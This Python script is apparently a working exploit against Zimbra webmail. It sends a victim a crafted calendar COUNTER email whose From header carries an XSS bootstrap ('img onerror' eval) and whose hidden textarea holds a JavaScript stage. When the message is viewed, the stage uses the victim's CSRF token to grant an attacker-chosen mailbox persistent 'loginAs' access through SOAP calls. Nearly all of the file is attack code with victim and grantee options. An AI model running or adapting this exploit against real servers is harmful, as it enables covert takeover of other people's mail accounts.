#!/usr/bin/env python3
"""Send a Classic COUNTER XSS that grants persistent `loginAs` access."""

from __future__ import annotations

import argparse
import html
import json
import smtplib
import sys
import uuid
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.policy import SMTP
from xml.sax.saxutils import escape, quoteattr

from classic_counter_from_xss import (
    build_calendar,
    calendar_attendee,
    clean_header,
    valid_fqdn,
)


BOOTSTRAP_LOCAL = "<img src=x onerror='for(i=length;i--;)eval(top[i].x.value)'>"


def loginas_stage(grantee: str, draft_subject: str | None = None) -> str:
    if (
        "@" not in grantee
        or len(grantee) > 320
        or any(ord(char) < 32 or ord(char) == 127 for char in grantee)
    ):
        raise RuntimeError("--grantee must be an ordinary mailbox address")
    grant = (
        '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
        '<soap:Header><context xmlns="urn:zimbra"/></soap:Header><soap:Body>'
        '<GrantPermissionRequest xmlns="urn:zimbraMail">'
        f'<ace right="loginAs" gt="usr" d={quoteattr(grantee)}/>'
        '</GrantPermissionRequest></soap:Body></soap:Envelope>'
    )
    query = (
        '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
        '<soap:Header><context xmlns="urn:zimbra"/></soap:Header><soap:Body>'
        '<GetPermissionRequest xmlns="urn:zimbraMail"><ace right="loginAs"/>'
        '</GetPermissionRequest></soap:Body></soap:Envelope>'
    )
    draft = (
        '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
        '<soap:Header><context xmlns="urn:zimbra"/></soap:Header><soap:Body>'
        '<SaveDraftRequest xmlns="urn:zimbraMail"><m>'
        f'<su>{escape(draft_subject or "")}</su>'
        '<mp ct="text/plain"><content>Persistent loginAs access established.</content></mp>'
        '</m></SaveDraftRequest></soap:Body></soap:Envelope>'
    )
    return (
        "(()=>{if(top.__counterLoginAs)return;top.__counterLoginAs=1;"
        "top.__counterLoginAsState={state:'starting'};try{"
        "const c=top.csrfToken||top.localStorage.getItem('csrfToken')||'';"
        "top.__counterLoginAsState={state:'granting',csrf:!!c};"
        f"const grantee={json.dumps(grantee.lower())};"
        "const post=(u,b,f)=>{const x=new XMLHttpRequest();x.open('POST',u,true);"
        "x.setRequestHeader('Content-Type','application/soap+xml');"
        "if(c)x.setRequestHeader('X-Zimbra-Csrf-Token',c);"
        "x.onreadystatechange=()=>{if(x.readyState===4)f(x)};x.send(b)};"
        "const has=x=>{if(x.status!==200)return false;const d=new DOMParser().parseFromString(x.responseText,'application/xml');"
        "return[...d.getElementsByTagNameNS('*','ace')].some(a=>a.getAttribute('right')==='loginAs'&&"
        "a.getAttribute('gt')==='usr'&&!['1','true'].includes(a.getAttribute('deny'))&&"
        "(a.getAttribute('d')||'').toLowerCase()===grantee)};"
        "const valid=(x,n)=>x.status===200&&new DOMParser().parseFromString(x.responseText,'application/xml')"
        ".getElementsByTagNameNS('*',n).length===1;"
        f"post('/service/soap/GrantPermissionRequest',{json.dumps(grant)},g=>{{"
        "if(!valid(g,'GrantPermissionResponse')){top.__counterLoginAsState={state:'failed',grant:g.status};"
        "top.alert('LOGINAS_FAILED_GRANT_'+g.status);return}"
        "top.__counterLoginAsState={state:'querying',grant:g.status,grantBody:g.responseText.slice(0,1000)};"
        f"post('/service/soap/GetPermissionRequest',{json.dumps(query)},q=>"
        "{if(!has(q)){top.__counterLoginAsState={state:'failed',grant:g.status,query:q.status};"
        "top.alert('LOGINAS_FAILED_'+g.status+'_'+q.status);return}"
        "top.__counterLoginAsState={state:'complete',grant:g.status,query:q.status};"
        "top.alert('LOGINAS_GRANTED');"
        + (f"post('/service/soap/SaveDraftRequest',{json.dumps(draft)},d=>{{"
           "top.__counterLoginAsState.save=d.status;"
           "if(!valid(d,'SaveDraftResponse'))top.alert('LOGINAS_GRANTED_DRAFT_FAILED_'+d.status)})"
           if draft_subject is not None else "")
        + "})});}"
        "catch(e){top.__counterLoginAsState={state:'error',error:String(e)};top.alert('LOGINAS_ERROR')}})()"
    )


def build_message(victim: str, subject: str, uid: str, from_header: str, stage: str) -> bytes:
    message = MIMEMultipart("mixed", policy=SMTP.clone(max_line_length=998))
    message["From"] = from_header
    message["To"] = victim
    message["Subject"] = subject
    message["Message-ID"] = f"<{uuid.uuid4()}@attacker.invalid>"
    message["Content-Class"] = "urn:content-classes:calendarmessage"

    alternative = MIMEMultipart("alternative", policy=SMTP.clone(max_line_length=998))
    alternative.attach(MIMEText("A new meeting time was proposed.", "plain", "utf-8"))
    alternative.attach(
        MIMEText(
            '<textarea id=x style="display:none">'
            f"{html.escape(stage, quote=False)}</textarea>",
            "html",
            "utf-8",
        )
    )
    message.attach(alternative)

    calendar = MIMEText(
        build_calendar(victim, calendar_attendee(from_header), uid, 1),
        "calendar",
        "utf-8",
    )
    calendar.replace_header(
        "Content-Type",
        'text/calendar; method="COUNTER"; charset="utf-8"',
    )
    message.attach(calendar)
    return message.as_bytes()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--smtp-host", required=True, help="Zimbra SMTP host")
    parser.add_argument("--smtp-port", type=int, default=25, help="SMTP port")
    parser.add_argument("--victim", required=True, help="Victim mailbox address")
    parser.add_argument("--grantee", required=True, help="Attacker mailbox receiving loginAs")
    parser.add_argument("--draft-subject", help="Also save a victim Draft with this subject (optional; grant success is independent)")
    parser.add_argument("--envelope-from", default="bounce@attacker.invalid")
    parser.add_argument("--from-domain", help="malicious From domain")
    parser.add_argument("--subject", help="message subject; default is randomized")
    args = parser.parse_args()

    try:
        victim = clean_header(args.victim, "--victim")
        envelope_from = clean_header(args.envelope_from, "--envelope-from")
        subject = clean_header(
            args.subject or f"Proposed new time {uuid.uuid4()}",
            "--subject",
        )
        if "@" not in victim or "@" not in envelope_from:
            raise RuntimeError("--victim and --envelope-from must contain domains")
        from_domain = clean_header(
            args.from_domain or envelope_from.rsplit("@", 1)[1],
            "--from-domain",
        )
        if not valid_fqdn(from_domain):
            raise RuntimeError("--from-domain must be a valid FQDN")
        if not 1 <= args.smtp_port <= 65535:
            raise RuntimeError("--smtp-port must be between 1 and 65535")
        quoted_local = f'"{BOOTSTRAP_LOCAL}"'
        if len(quoted_local.encode("ascii")) != 62:
            raise RuntimeError("unexpected bootstrap length")
        draft_subject = (
            clean_header(args.draft_subject, "--draft-subject")
            if args.draft_subject is not None else None
        )
        grantee = clean_header(args.grantee, "--grantee")
        stage = loginas_stage(grantee, draft_subject)
        from_header = f"{quoted_local}@{from_domain}"
        message = build_message(
            victim,
            subject,
            f"counter-loginas-{uuid.uuid4().hex}",
            from_header,
            stage,
        )
    except RuntimeError as exc:
        parser.error(str(exc))

    try:
        with smtplib.SMTP(args.smtp_host, args.smtp_port, timeout=20) as smtp:
            smtp.ehlo("attacker.invalid")
            smtp.sendmail(envelope_from, [victim], message)
    except (OSError, smtplib.SMTPException) as exc:
        print(f"[-] SMTP transaction failed: {exc}", file=sys.stderr)
        return 1

    print(f"[+] SMTP accepted the persistent-access message for {victim}")
    print(f"[*] subject: {subject}")
    if draft_subject is not None:
        print(f"[*] optional victim Draft: {draft_subject}")
    print("[*] trigger: select the message once in the Classic right-side reading-pane layout")
    print("[*] successful execution displays LOGINAS_GRANTED")
    print("[!] cleanup: the victim owner or an administrator must revoke this ACE:")
    print(
        '<RevokePermissionRequest xmlns="urn:zimbraMail">'
        f'<ace right="loginAs" gt="usr" d={quoteattr(grantee)}/>'
        "</RevokePermissionRequest>"
    )
    if draft_subject is not None:
        print(f"[!] cleanup: delete the victim Draft with subject {draft_subject!r}")
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        print("\n[-] interrupted", file=sys.stderr)
        raise SystemExit(130)
